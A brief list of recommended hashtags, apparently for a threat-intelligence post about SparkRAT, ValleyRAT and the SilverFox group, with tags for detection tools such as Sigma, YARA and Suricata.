**Recommended Hashtags:**  
`#ThreatIntelligence` `#MalwareAnalysis` `#OSINT` `#IOC` `#SparkRAT` `#SilverFox` `#ValleyRAT` `#DFIR` `#ThreatHunting` `#DetectionEngineering` `#Sigma` `#YARA` `#Suricata` `#GoMalware` `#WebSocketC2`

